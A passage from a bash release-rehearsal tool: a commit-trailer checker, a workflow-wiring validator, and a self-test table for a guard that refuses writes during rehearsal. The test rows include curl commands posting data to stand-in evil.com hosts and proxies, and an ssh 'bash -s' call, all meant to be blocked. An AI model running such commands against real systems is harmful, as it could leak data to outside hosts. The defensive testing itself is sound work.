        rc=$(awk -F'\t' -v n="$s" 'NR > 1 && $1 == n { r = $2 } END { print r }' "$st/stages.tsv")
        if [ "$sig" != - ] && [ -f "$st/logs/${s//:/_}.log" ]; then
            hit=$(grep -m1 -E -- "$sig" "$st/logs/${s//:/_}.log" | cut -c1-160)
            [ -n "$hit" ] && { echo "OPEN in $s: $hit"; return; }
        fi
        [ "$rc" = 0 ] || notrun="$notrun $s(${rc:-not run})"
    done
    case $row in
        D7) dledger_d7 "$st" "$notrun"; return ;;
    esac
    if [ -n "$notrun" ]; then echo "NOT CLEARED: its stage did not finish green:$notrun"; else echo CLEAR; fi
}

# D7: the bump commit must carry exactly one valid Author-Cop trailer and must not carry forbidden attribution trailers.
dledger_d7() {
    local st=$1 notrun=$2 bad bad_ac ac_cnt
    [ -f "$st/bump.msg" ] || { echo "NOT CLEARED: the ship stage made no bump commit"; return; }
    bad=$(grep -iE "$FORBIDDEN_BUMP_TRAILER_RE" "$st/bump.msg" | head -1 || true)
    if [ -n "$bad" ]; then echo "OPEN in the bump commit: $bad"; return; fi
    bad_ac=$(grep -iE '^Author-Cop:' "$st/bump.msg" | grep -vE "$AUTHOR_COP_RE" | head -1 || true)
    if [ -n "$bad_ac" ]; then echo "OPEN in the bump commit: invalid Author-Cop trailer: $bad_ac"; return; fi
    ac_cnt=$(grep -cE "$AUTHOR_COP_RE" "$st/bump.msg" 2>/dev/null || true); ac_cnt=${ac_cnt:-0}
    if [ "$ac_cnt" -gt 1 ]; then echo "OPEN in the bump commit: duplicate Author-Cop trailer"
    elif [ ! -f "$st/bump.already" ] && [ "$ac_cnt" -ne 1 ]; then echo "OPEN in the bump commit: no valid Author-Cop trailer"
    elif [ -n "$notrun" ]; then echo "NOT CLEARED: the trailer is right, but its stage did not finish green:$notrun"
    else echo CLEAR; fi
}

# wiring WORKFLOW TRAIN -> 0 when the rehearsal workflow is wired the way nightly_train.sh --in-run reads its run. The
# train finds its lane jobs by NAME (INRUN_INLINE_LANES and INRUN_MODELS exactly; "<INRUN_CALLER> / <job>" too) and a
# job's proof of C by STEP NAME (its three capture prefixes, then C: night-commit, assert, and relay), so a renamed job
# or step is a lane that reads not_measured every night, and a job named "<INRUN_CALLER> / x" would vote as a lane:
# nightly.yml holds its lanes inline (DEVOPS-001), so it has none. C is the output of the one job that runs --pick-c;
# the models and rehearse jobs take it from there, and the lanes take it through the job that runs lanes_pick_c.sh,
# which is handed it as REF (an empty REF would pick another commit). The gate and night-c jobs emit the night-commit
# step that night_head and lanes_run capture. Each lane job checks out and asserts C and passes only on its own measure
# job's green. The models job's conclusion is the models lane: it checks out and asserts C, its relay step may not fail
# quietly, the relayed step runs only on a bundle the relay named and passes only on green or red, and a step fails the
# job on anything but green. Another job of the models job's name (the nightly lane's, skipped in a rehearsal) may hold
# no rehearsal-pick assert or relay step. The night needs the pick, every lane and the models job, or the train reads a run whose
# lanes still run, and hands the train C and its own run.
wiring() {
    local wf=$1 tr=$2 bad="" at lat from caller wfl inl models lane lk lks=() mk rk pk pl gk nk k b found caps
    [ -f "$wf" ] || { printf '%s is missing' "$wf"; return 1; }
    [ -f "$tr" ] || { printf '%s is missing' "$tr"; return 1; }
    wr_tv() { sed -n "s/^$1=\"\\([^\"]*\\)\"\$/\\1/p" "$tr"; }
    from=$(wr_tv INRUN_FROM); caller=$(wr_tv INRUN_CALLER); wfl=$(wr_tv INRUN_WF); models=$(wr_tv INRUN_MODELS); inl=$(wr_tv INRUN_INLINE_LANES)
    { [ -n "$caller" ] && [ -n "$wfl" ] && [ -n "$models" ] && [ -n "$inl" ]; } || { printf 'miswired: the train names no INRUN_CALLER, INRUN_WF, INRUN_MODELS or INRUN_INLINE_LANES'; return 1; }
    [ "$from" = ".github/workflows/$WORKFLOW" ] || bad="$bad train(INRUN_FROM=$from)"
    [ "$wfl" = ".github/workflows/$WORKFLOW" ] || bad="$bad train(INRUN_WF=$wfl)"
    # the train's distinct capture prefixes, in file order: night-commit (night_head, lanes_run), assert (inrun_read,
    #   lanes_run), and relay (inrun_read). Repeated captures of the same prefix are deduped so each counts once
    mapfile -t caps < <(grep -o 'capture("^[^"(]*(?<s>\[0-9a-f\]{40})\$")' "$tr" | sed 's/^capture("^//; s/(?<s>.*$//' | awk '!s[$0]++')
    [ "${#caps[@]}" -eq 3 ] || { printf 'miswired: the train has %s distinct step-name captures, not 3' "${#caps[@]}"; return 1; }
    # wr_named NAME -> the key of each job whose name: is NAME; wr_with ERE -> the key of each job with a line matching ERE
    wr_named() { awk -v n="$1" '/^jobs:$/ { j = 1; next } !j { next } /^  [A-Za-z0-9_-]+:$/ { k = substr($1, 1, length($1) - 1); next }
        /^    name: / { v = $0; sub(/^    name: /, "", v); sub(/[ \t]+#.*$/, "", v); if (v == n || (P != "" && index(v, P) == 1)) print k }' P="${2:-}" "$wf"; }
    wr_with() { awk -v re="$1" '/^jobs:$/ { j = 1; next } !j { next } /^  [A-Za-z0-9_-]+:$/ { k = substr($1, 1, length($1) - 1); next } $0 ~ re && !(k in s) { s[k]; print k }' "$wf"; }
    # wr_step BLOCK LINE -> the step of a job block (from its `      - ` line to the next) holding the exact line LINE
    wr_step() { awk -v l="$2" '/^      - / { if (hit) exit; s = "" } { s = s $0 "\n" } $0 == l { hit = 1 } END { if (hit) printf "%s", s }' <<< "$1"; }
    wr_one() { [ -n "$1" ] && [ "$1" = "${1%%$'\n'*}" ]; }
    # wr_needs BLOCK -> the keys a job block's needs: line names, one per line
    wr_needs() { sed -n 's/^    needs: \[\{0,1\}\([^]]*\)\]\{0,1\}$/\1/p' <<< "$1" | tr -d ' ' | tr ',' '\n'; }
    found=$(wr_named "" "$caller / "); [ -z "$found" ] || bad="$bad $caller(prefix:$(printf '%s' "$found" | tr '\n' ','))"
    gk=$(wr_with 'nightly_manifest[.]py gate ')
    if wr_one "$gk"; then b=$(job_block "$wf" "$gk")
        found=$(wr_step "$b" "      - name: ${caps[0]}\${{ steps.gate.outputs.sha }}")
        if [ -z "$found" ]; then bad="$bad gate(night-commit)"
        else
            grep -qxF "        if: steps.gate.outputs.decision == 'build' || steps.gate.outputs.decision == 'reused'" <<< "$found" \
                || bad="$bad gate(night-commit-if)"
        fi
    else bad="$bad gate(run)"; fi
    nk=$(wr_with 'LANES_NIGHT_ONLY=1 bash scripts/release/lanes_pick_c[.]sh ')
    if wr_one "$nk"; then b=$(job_block "$wf" "$nk")
        found=$(wr_step "$b" "      - name: ${caps[0]}\${{ steps.c.outputs.c }}")
        [ -n "$found" ] || bad="$bad night-c(night-commit)"
    else bad="$bad night-c(run)"; fi
    pk=$(wr_with '[$][(]bash scripts/release/rehearse[.]sh --pick-c '); pl=$(wr_with 'bash scripts/release/lanes_pick_c[.]sh c "[$]GITHUB_REPOSITORY" "[$]REF" ')
    wr_one "$pk" || bad="$bad pick(run)"
    at="\${{ needs.${pk%%$'\n'*}.outputs.c }}"
    if wr_one "$pl"; then b=$(job_block "$wf" "$pl")
        grep -qxF "          REF: $at" <<< "$b" || bad="$bad $caller(ref-C)"
        grep -qxF "${pk:-none}" <<< "$(wr_needs "$b")" || bad="$bad $caller(pick-needs)"
    else bad="$bad $caller(pick)"; fi
    lat="\${{ needs.${pl%%$'\n'*}.outputs.c }}"
    # an inline lane's jobs carry no caller's name, so the lane that judges jobs by name may be told of none
    [ -z "$(grep -E '^ *LANES_CALLER:' "$wf" | grep -vxF "          LANES_CALLER: \${{ '' }}")" ] || bad="$bad $caller(caller)"
    for lane in ${inl//|/ }; do
        lk=$(wr_named "$lane")
        wr_one "$lk" || { bad="$bad $lane(name)"; continue; }
        lks+=("$lk"); b=$(job_block "$wf" "$lk"); found=$(wr_needs "$b")
        { grep -qxF "${pl:-none}" <<< "$found" && grep -qxF "measure-$lk" <<< "$found"; } || bad="$bad $lane(needs)"
        grep -qxF "          ref: $lat" <<< "$b" || bad="$bad $lane(checkout-at-C)"
        found=$(wr_step "$b" "      - name: ${caps[1]}$lat")
        grep -qxF "          REF: $lat" <<< "$found" || bad="$bad $lane(assert-C)"
        grep -qxF '        run: bash scripts/release/release_lanes.sh assert-head "$REF"' <<< "$found" || bad="$bad $lane(assert)"
        grep -qxF "      VERDICT: \${{ needs.measure-$lk.outputs.verdict }}" <<< "$b" || bad="$bad $lane(verdict)"
        grep -qxF '      - run: test "$VERDICT" = green' <<< "$b" || bad="$bad $lane(green-only)"
        ! grep -q 'continue-on-error' <<< "$b" || bad="$bad $lane(continue-on-error)"
    done
    mk=""
    for k in $(wr_named "$models"); do b=$(job_block "$wf" "$k")
        if grep -qF -e "      - name: ${caps[1]}$at" -e "      - name: ${caps[2]}" <<< "$b"; then mk="$mk${mk:+$'\n'}$k"; fi
    done
    if wr_one "$mk"; then b=$(job_block "$wf" "$mk")
        grep -qxF "${pk:-none}" <<< "$(wr_needs "$b")" || bad="$bad $models(needs)"
        grep -qxF "      C: $at" <<< "$b" || bad="$bad $models(C)"
        grep -qxF "          ref: $at" <<< "$b" || bad="$bad $models(checkout-at-C)"
        grep -qxF '          [ "$h" = "$C" ] || { echo "::error::HEAD is $h, not C $C"; exit 1; }' <<< "$(wr_step "$b" "      - name: ${caps[1]}$at")" \
            || bad="$bad $models(assert)"
        grep -qE '^        run: setsid --wait bash scripts/release/models_nightly\.sh --relay --commit "\$C" .*--measure crux$' <<< "$(wr_step "$b" "        id: relay")" \
            || bad="$bad $models(relay)"
        ! grep -q 'continue-on-error' <<< "$b" || bad="$bad $models(continue-on-error)"
        found=$(wr_step "$b" "      - name: ${caps[2]}$at")
        if [ -z "$found" ]; then bad="$bad $models(relayed)"
        else
            grep -qxF "        if: steps.relay.outputs.bundle != ''" <<< "$found" || bad="$bad $models(relayed-if)"
            { grep -qxF '          STATE: ${{ steps.relay.outputs.state }}' <<< "$found" \
                && grep -qF '          case "$STATE" in green|red) ;; *) ' <<< "$found"; } || bad="$bad $models(relayed-state)"
        fi
        grep -qxF '          [ "$STATE" = green ] || { echo "::error::models RED on C $C: $REASON"; exit 1; }' <<< "$b" || bad="$bad $models(green-only)"
    else bad="$bad $models(name)"; fi
    rk=$(wr_with '^ +bash scripts/release/rehearse[.]sh --run ')
    if wr_one "$rk"; then b=$(job_block "$wf" "$rk"); found=$(wr_needs "$b")
        for k in "$pk" "${lks[@]}" "$mk"; do
            grep -qxF "${k:-none}" <<< "$found" || { bad="$bad $rk(needs)"; break; }
        done
        grep -qxF "      C: $at" <<< "$b" || bad="$bad $rk(C)"
        grep -qE '^ +bash scripts/release/rehearse\.sh --run .*--commit "\$C" --in-run "\$GITHUB_RUN_ID"( |$)' <<< "$b" || bad="$bad $rk(in-run)"
        # D2: the models job uploads its bundle, the night downloads it and hands the directory to t2
        grep -qxF '          name: models-crux-relayed' <<< "$(job_block "$wf" "$mk")" || bad="$bad $rk(crux-bundle)"
        grep -qxF '          name: models-crux-relayed' <<< "$b" || bad="$bad $rk(crux-take)"
        grep -qE '^          RELEASE_REHEARSAL_CRUX_DIR: .*models-crux-relayed' <<< "$b" || bad="$bad $rk(crux-dir)"
    else bad="$bad night(run)"; fi
    if [ -n "$bad" ]; then printf 'miswired:%s' "$bad"; return 1; fi
    printf '"%s" of %s and "%s", on C by "%s<C>", "%s<C>" and "%s<C>"' "$inl" "$wfl" "$models" "${caps[0]}" "${caps[1]}" "${caps[2]}"
}
# job_block WORKFLOW JOB -> the lines of job JOB, from `  JOB:` to the next job
job_block() {
    awk -v j="  $2:" '$0 == j { f = 1; next } f && /^  [^ #]/ { exit } f' "$1"
}

# ------------------------------------------------------------------ case table --
selftest_cleanup() { [ -n "${tmp:-}" ] && case "$tmp" in ?*/tmp.?*) rm -rf -- "${tmp:?}" ;; esac; }

selftest() {
    local tmp pass=0 fail=0 st el
    tmp="$(mktemp -d)"
    case "$tmp" in ?*/tmp.?*) : ;; *) echo "mktemp gave '${tmp:-}', refusing"; return 2 ;; esac
    trap selftest_cleanup RETURN
    st="$tmp/st"; el="$tmp/else"
    mkdir -p "$st/clone" "$st/tmp" "$el" || return 2
    # c WANT TOOL CWD ARG... : the guard's verdict on one call
    c() {
        local want=$1 tool=$2 cwd=$3 got
        shift 3
        got=$(cd "$cwd" && CARGO_HOME="${CH:-$HOME/.cargo}" wg_classify "$tool" "$st" "$cwd" "$@")
        if [ "${got%% *}" = "$want" ]; then pass=$((pass + 1))
        else printf '  BROKE %-5s %s %s -> %s\n' "$want" "$tool" "$*" "$got"; fail=$((fail + 1)); fi
    }
    # must refuse: every write H10 names, and unknowns
    c WRITE git "$st/clone" push origin main
    c WRITE git "$st/clone" push --tags
    c WRITE git "$el" -C "$st/clone" push
    c WRITE git "$st/clone" -c user.name=x push origin HEAD:refs/heads/x
    c WRITE git "$st/clone" tag -a v1 -m x
    c WRITE git "$st/clone" tag v1
    c WRITE git "$st/clone" tag v1 HEAD
    c WRITE git "$st/clone" tag -d v1
    c WRITE git "$st/clone" tag -f v1 HEAD
    c WRITE git "$st/clone" tag -s v1 -m x
    c WRITE git "$st/clone" tag --sort=-creatordate v1
    c WRITE git "$el" commit -m x
    c WRITE git "$el" fetch -q origin main
    c WRITE git "$st/clone" -C "$el" commit -m x
    c WRITE git "$st/clone" --git-dir="$el/.git" update-ref refs/heads/x HEAD
    c WRITE git "$el" worktree add "$st/wt"
    c WRITE git "$el" branch release-1
    c WRITE git "$st/clone" config --global user.name x
    c WRITE git "$el" frobnicate
    c WRITE gh "$st/clone" release create v1 --draft
    c WRITE gh "$st/clone" release edit v1 --draft=false
    c WRITE gh "$st/clone" release upload v1 a.tgz
    c WRITE gh "$st/clone" release delete v1
    c WRITE gh "$st/clone" workflow run binary-release.yml --ref v1
    c WRITE gh "$st/clone" workflow run clean-room.yml -f ref=v1
    c WRITE gh "$st/clone" issue create --title x
    c WRITE gh "$st/clone" issue comment 1 --body x
    c WRITE gh "$st/clone" issue close 1
    c WRITE gh "$st/clone" issue edit 1 --milestone 0.71.0
    c WRITE gh "$st/clone" pr create --base main
    c WRITE gh "$st/clone" pr merge 1 --squash --auto
    c WRITE gh "$st/clone" pr comment 1 --body x
    c WRITE gh "$st/clone" pr edit 1 --milestone x
    c WRITE gh "$st/clone" pr checkout 1
    c WRITE gh "$st/clone" run rerun 1 --failed
    c WRITE gh "$st/clone" run cancel 1
    c WRITE gh "$st/clone" label create x
    c WRITE gh "$st/clone" secret set X
    c WRITE gh "$st/clone" auth login
    c WRITE gh "$st/clone" frobnicate now
    c WRITE gh "$st/clone" api -X PATCH repos/o/r/milestones/1 -f state=closed
    c WRITE gh "$st/clone" api repos/o/r/issues -f title=x
    c WRITE gh "$st/clone" api repos/o/r/issues/1/comments -F body=@f
    c WRITE gh "$st/clone" api repos/o/r/git/refs --input ref.json
    c WRITE gh "$st/clone" api --method=DELETE repos/o/r/git/refs/tags/v1
    c WRITE gh "$st/clone" api --method DELETE repos/o/r/git/refs/tags/v1
    c WRITE gh "$st/clone" api -XPOST repos/o/r/dispatches
    c WRITE gh "$st/clone" api -X put repos/o/r/x
    c WRITE gh "$st/clone" api graphql -f 'query=mutation { closeIssue(input: {}) { clientMutationId } }'
    c WRITE cargo "$st/clone" publish -p aprender
    c WRITE cargo "$st/clone" +stable publish
    c WRITE cargo "$st/clone" --locked publish --allow-dirty
    c WRITE cargo "$st/clone" yank --version 1.0.0 aprender
    c WRITE cargo "$st/clone" owner --add x aprender
    c WRITE cargo "$st/clone" login
    CH="$el" c WRITE cargo "$st/clone" install aprender
    c WRITE cargo "$st/clone" install --root "$el" aprender
    c WRITE curl "$st/clone" -X POST https://api.github.com/x
    c WRITE curl "$st/clone" -XDELETE https://api.github.com/x
    c WRITE curl "$st/clone" --request PATCH https://x
    c WRITE curl "$st/clone" -d x=1 https://x
    c WRITE curl "$st/clone" --data-binary @f https://x
    c WRITE curl "$st/clone" --json '{}' https://x
    c WRITE curl "$st/clone" -F f=@a https://x
    c WRITE curl "$st/clone" -T a.tgz https://uploads.github.com/x
    c WRITE curl "$st/clone" -T a.tgz http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" -d '{}' http://127.0.0.1.evil.com/x
    c WRITE curl "$st/clone" -d '{}' http://user@127.0.0.1:8080/x
    c WRITE curl "$st/clone" --proxy http://evil:8080 -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" -x http://evil:8080 -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" --resolve 127.0.0.1:8080:1.2.3.4 -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" --connect-to 127.0.0.1:8080:evil.com:80 -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" -L -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" -d '{}' http://127.0.0.1:8080/a https://evil.com/b
    c WRITE curl "$st/clone" -K "$st/tmp/cfg" http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" --data-raw={} https://evil.com/b http://127.0.0.1:8080/a
    c WRITE curl "$st/clone" --socks5=evil:1080 -d '{}' http://127.0.0.1:8080/x
    c WRITE curl "$st/clone" -sSLd '{}' https://api.github.com/x
    c WRITE curl "$st/clone" -d '{}' -- http://127.0.0.1:8080/x -H https://evil.com/b
    c WRITE curl "$st/clone" -X DELETE http://127.0.0.1:8080/x
    c WRITE ssh "$st/clone" -o BatchMode=yes gx10 bash -s
    c WRITE scp "$st/clone" a gx10:b
    c WRITE sftp "$st/clone" gx10
    c WRITE rsync "$st/clone" a b
    # must pass: the reads the release scripts make, and local writes inside the state dir
    c READ git "$el" status --porcelain
    c READ git "$el" -C "$el" rev-parse HEAD
    c READ git "$el" log -1 --format=%H
    c READ git "$el" tag -l 'v*'
    c READ git "$el" tag --list --sort=-creatordate
    c READ git "$el" tag --points-at HEAD
    c READ git "$el" tag --sort=-creatordate
    c READ git "$el" tag --contains abc123
    c READ git "$el" tag
    c READ git "$el" ls-remote origin
    c READ git "$el" merge-base --is-ancestor a b
    c READ git "$el" config --get user.name
    c READ git "$el" config --global --get user.name
    c READ git "$el" branch --show-current
    c READ git "$el" branch
    c READ git "$el" worktree list
    c READ git "$el" remote -v
    c READ git "$el" symbolic-ref HEAD
    c READ git "$el" --version
    c READ git "$st/clone" commit -qm x
    c READ git "$st/clone" fetch -q origin main
    c READ git "$st/clone" worktree add -q -b release-1 "$st/ap/bump" origin/main
    c READ git "$el" -C "$st/clone" checkout -q --detach HEAD
    c READ git "$st/clone" add -A
    c READ gh "$st/clone" pr view 1 --json mergeCommit -q .mergeCommit.oid
    c READ gh "$st/clone" pr list --state merged --search x --json number,title
    c READ gh "$st/clone" pr checks 1
    c READ gh "$st/clone" run list -w clean-room.yml --json databaseId
    c READ gh "$st/clone" run view 1 --log
    c READ gh "$st/clone" run download 1 -n x -D "$st/tmp/x"
    c READ gh "$st/clone" release view v1 --json assets
    c READ gh "$st/clone" workflow view x
    c READ gh "$st/clone" issue view 1 --json state
    c READ gh "$st/clone" api repos/o/r/milestones
    c READ gh "$st/clone" api --paginate repos/o/r/issues -q .number
    c READ gh "$st/clone" api -X GET search/issues -f q=x
    c READ gh "$st/clone" api -H 'If-None-Match: "x"' repos/o/r/actions/runs
    c READ gh "$st/clone" api graphql -f 'query=query { viewer { login } }'
    c READ gh "$st/clone" --version
    c READ cargo "$st/clone" build --release
    c READ cargo "$st/clone" metadata --no-deps --format-version 1
    c READ cargo "$st/clone" publish --dry-run -p aprender
    c READ cargo "$st/clone" publish -n -p aprender
    c READ cargo "$st/clone" +nightly test --lib
    c READ cargo "$st/clone" install --root "$st/tmp/x" aprender --version =1.0.0
    CH="$st/cargo-home" c READ cargo "$st/clone" install aprender
    c READ curl "$st/clone" -fsSL https://x
    c READ curl "$st/clone" -X GET https://x
    c READ curl "$st/clone" -H 'If-None-Match: x' -o "$st/tmp/f" https://x
    c READ curl "$st/clone" -sSf -D "$st/tmp/h" https://x
    c READ curl "$st/clone" -sS -o "$st/tmp/b" -H 'Content-Type: application/json' -d '{"a":1}' http://127.0.0.1:32560/api/chat
    c READ curl "$st/clone" --connect-timeout 5 -d '{"a":1}' http://127.0.0.1:32560/api/chat
    c WRITE curl "$st/clone" --dat x https://evil.com
    c WRITE curl "$st/clone" --jso '{}' https://evil.com
    c WRITE curl "$st/clone" --upload f http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --req POST https://evil.com
    c WRITE curl "$st/clone" --req=DELETE http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --loc -d x http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --expand-data x http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --conf f http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --pro http://p:8080 -d x http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --ur https://evil.com -d x http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --data-r -o https://evil.com http://127.0.0.1:8080/
    c WRITE curl "$st/clone" --proxy-header -o -d pwn https://evil.com
    c WRITE curl "$st/clone" --user-a -o -d pwn https://evil.com
    c WRITE curl "$st/clone" --output-dir -o -d pwn https://evil.com
    c WRITE curl "$st/clone" -r -o -d pwn https://evil.com
    c READ curl "$st/clone" -fsSI --proto '=https' --tlsv1.2 --connect-timeout 10 --max-time 30 https://x
    printf '  %s guard rows\n' "$((pass))"
    selftest_runner
    selftest_stub
    selftest_seams
    selftest_cascade
    selftest_t2
    selftest_judge
    selftest_streak
    selftest_build_streak
    selftest_pick
    selftest_lanes_argv
    selftest_after_c
    selftest_wiring
    selftest_total || return # a line added below cannot turn a red table green
}

# The case table's own end: the total, and rc 0 only when no row broke. A function, so a row can run it: a mutant's
# table stops at its first broken row and never reaches this.
selftest_total() {
    printf -- '--- %s/%s rows ---\n' "$pass" "$((pass + fail))"
    [ "$fail" -eq 0 ]
}

# snip_run TEXT: run one of this file's own literal case-table setup snippets in THIS shell, so it sees the
# case table's functions and variables, exactly as the `eval` it replaces did. The text is written to a file
# under the selftest's $tmp and sourced; it is never an argument or an input from outside this file.
snip_run() {
    printf '%s\n' "$1" > "${tmp:?}/snip.sh" || return 2
    . "${tmp:?}/snip.sh"
}

# The stub end to end: a planted write in a stage is refused, recorded and turns the night red;
# a read runs the real tool. Also the by-path cargo call prepare_bump.sh makes.
selftest_stub() {
    local s="$tmp/stub" src="$tmp/src-home" envf o rc f
    mkdir -p "$s" "$src" || return 2
    # The source CARGO_HOME HAS credentials, so credentials_are_not_copied can fail on a host whose own
    # CARGO_HOME has none (a clean-room runner). The rest links to the real one, so reads still resolve.
    for f in registry git config.toml config bin; do
        [ -e "${CARGO_HOME:-$HOME/.cargo}/$f" ] && ln -sfn "${CARGO_HOME:-$HOME/.cargo}/$f" "$src/$f"
    done
    printf 'token = "planted"\n' > "$src/credentials.toml" && printf 'token = "planted"\n' > "$src/credentials" || return 2
    envf=$(CARGO_HOME="$src" install_guard "$s") || { printf '  BROKE install_guard failed\n'; fail=$((fail + 1)); return; }
    t() { # t NAME WANT_RC WANT_OUT CMD
        local name=$1 wrc=$2 wout=$3; shift 3
        rc=0; o=$( . "$envf"; export WG_STAGE=plant; cd "$s" && bash -c "$*" 2>&1 ) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s) out=%s\n' "$name" "$rc" "$wrc" "${o:0:160}"; fail=$((fail + 1)); fi
    }
    t a_planted_push_is_refused 97 "REHEARSAL WRITE REFUSED (H10): git push" 'git push origin main'
    t a_planted_tag_is_refused 97 "git tag" 'git tag -a v9.9.9 -m x'
    t a_planted_release_is_refused 97 "gh release create" 'gh release create v9.9.9 --draft'
    t cargo_by_path_is_guarded 97 "cargo publish" '"$CARGO_HOME/bin/cargo" publish -p x'
    t a_read_runs_the_real_tool 0 "git version" 'git --version'
    t credentials_are_not_copied 1 "" 'test -e "$CARGO_HOME/credentials.toml" || test -e "$CARGO_HOME/credentials"'
    t the_registry_token_is_unset 0 "unset" 'echo ${CARGO_REGISTRY_TOKEN:-unset}'
    if awk -F'\t' '$1 == "plant" && $2 == "git" && $3 == "WRITE" && $6 ~ /^push / { f = 1 } END { exit !f }' "$s/calls.tsv"; then
        pass=$((pass + 1))
    else printf '  BROKE %-44s calls.tsv: %s\n' the_refused_push_is_recorded "$(tr '\n' '|' < "$s/calls.tsv")"; fail=$((fail + 1)); fi
    if awk -F'\t' '$1 == "plant" && $2 == "git" && $3 == "READ" && $6 ~ /^--version/ { f = 1 } END { exit !f }' "$s/calls.tsv"; then
        pass=$((pass + 1))
    else printf '  BROKE %-44s calls.tsv has no READ row\n' the_read_is_recorded; fail=$((fail + 1)); fi
}

# The release scripts' rehearsal seams: the lane reader they read in place of a dispatch
# (lib_rehearsal.sh), a stage log that carries what autopilot.sh said only into RELEASE_AP, and the
# hand-off that makes the ship stage's bump commit the in-state origin's main.
selftest_seams() {
    local s="$tmp/seams" c=c0ffee00c0ffee00c0ffee00c0ffee00c0ffee00 n=0 o rc st h
    mkdir -p "$s" || return 2
    lrow() { # lrow LANE STATE RUN_ID RUN_HEAD REASON -> one bundle row, nightly_train.sh's columns
        printf '%s\tgate\t%s\tx.yml\t%s\t%s\tsuccess\t1\t-\t-\t%s\t0\n' "$@"
    }
    bundle() { # bundle DAY BUNDLE_C ROW...
        local f="$s/l$n/train/$1/bundle.tsv" bc=$2
        mkdir -p -- "$s/l$((n))/train/$1" || return 2; shift 2
        { printf 'lane\tkind\tstate\tproducer\trun_id\trun_head\tconclusion\tattempt\tstarted\tended\treason\thours_lost\n'
          printf '%s\n' "$@"; printf '# C\t%s\n' "$bc"; } > "$f"
    }
    l() { # l NAME WANT_RC WANT_OUT LANE SETUP -- rehearsal_lane for C over a fresh train dir
        local name=$1 wrc=$2 wout=$3 lane=$4
        n=$((n + 1)); mkdir -p -- "$s/l$((n))/train" || return 2
        snip_run "$5"
        rc=0; o=$( . "$SCRIPT_DIR/lib_rehearsal.sh" || exit 9
                   RELEASE_REHEARSAL_TRAIN="$s/l$n/train" RELEASE_REHEARSAL_C=${LC-$c} rehearsal_lane "$lane" 2>&1 ) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s) out=%s\n' "$name" "$rc" "$wrc" "${o:0:160}"; fail=$((fail + 1)); fi
    }
    l lane_green_on_c_reads_its_run 0 4242 cleanroom-cpu \
        'bundle d "$c" "$(lrow cleanroom-cpu green 4242 $c -)"'
    l lane_red_is_not_green 1 "red: job failed" cleanroom-cpu 'bundle d "$c" "$(lrow cleanroom-cpu red 4242 $c "job failed")"'
    l lane_not_measured_is_not_green 1 "not_measured: no producer" assets 'bundle d "$c" "$(lrow assets not_measured - - "no producer")"'
    l lane_green_on_another_head_is_not 1 "not_measured: cleanroom-cpu read green on beef" cleanroom-cpu \
        'bundle d "$c" "$(lrow cleanroom-cpu green 4242 beef -)"'
    l lane_green_without_run_id_is_not 1 "read green with no run id" cleanroom-cpu 'bundle d "$c" "$(lrow cleanroom-cpu green - $c -)"'
    l lane_missing_row_is_not 1 "the train bundle has no assets row" assets 'bundle d "$c" "$(lrow cleanroom-cpu green 4242 $c -)"'
    l lane_bundle_for_another_c_is_not 1 "the train bundle is for beef" cleanroom-cpu 'bundle d beef "$(lrow cleanroom-cpu green 4242 $c -)"'
    l lane_two_bundles_is_not 1 "2 train bundles" cleanroom-cpu \
        'bundle d1 "$c" "$(lrow cleanroom-cpu green 4242 $c -)"; bundle d2 "$c" "$(lrow cleanroom-cpu green 4243 $c -)"'
    l lane_no_bundle_is_not 1 "0 train bundles" cleanroom-cpu ':'
    LC="" l lane_no_c_is_not 1 "RELEASE_REHEARSAL_C is unset" cleanroom-cpu 'bundle d "$c" "$(lrow cleanroom-cpu green 4242 $c -)"'
    # run_stage: autopilot.sh `say`s into RELEASE_AP/STATUS, not stdout; this stage's STOP and the gate
    # log it wrote reach the stage log, and an earlier stage's STATUS lines and untouched files do not.
    # rewritten.log keeps its mtime (epoch 0) across the rewrite: only its content says the stage wrote it
    st="$s/rs"; mkdir -p "$st/clone" "$st/logs" "$st/ap" || return 2
    printf '2026-10-07T00:00:00Z STOP an earlier stage\n' > "$st/ap/STATUS"
    printf 'stale\n' > "$st/ap/old-gate.log"
    printf 'before-stage\n' > "$st/ap/rewritten.log"; touch -d @0 -- "$st/ap/rewritten.log"
    printf 'export RELEASE_AP=%q\n' "$st/ap" > "$st/env"
    rc=0; run_stage "$st" "$st/env" ap:tag 'printf "2026-10-08T00:00:00Z STOP the tag gate refused\n" >> "$RELEASE_AP/STATUS"; printf "FAIL  NOT_MEASURED: x\n" > "$RELEASE_AP/tag-coverage.log"; printf "this-stage\n" > "$RELEASE_AP/rewritten.log"; touch -d @0 -- "$RELEASE_AP/rewritten.log"; exit 1' 0.0.0 || rc=$?
    o=$(stage_tail "$st" ap:tag)
    if [ "$rc" = 1 ] && [ "$o" = "2026-10-08T00:00:00Z STOP the tag gate refused" ] \
        && grep -qx 'FAIL  NOT_MEASURED: x' "$st/logs/ap_tag.log" && ! grep -q 'an earlier stage' "$st/logs/ap_tag.log" \
        && ! grep -q stale "$st/logs/ap_tag.log" && grep -qx this-stage "$st/logs/ap_tag.log"; then pass=$((pass + 1))
    else printf '  BROKE %-44s rc=%s tail=%s log=%s\n' run_stage_carries_this_stages_status "$rc" "$o" "$(tr '\n' '|' < "$st/logs/ap_tag.log" | cut -c1-200)"; fail=$((fail + 1)); fi
    # handoff_bump: one bump commit on C becomes origin's main and RELEASE_REHEARSAL_MC; none, or two, do not
    hb() { # hb NAME WANT_RC COMMITS -> a state dir with C, an in-state origin, a clone and its bump worktree
        local name=$1 wrc=$2 k=$3 i cc mc
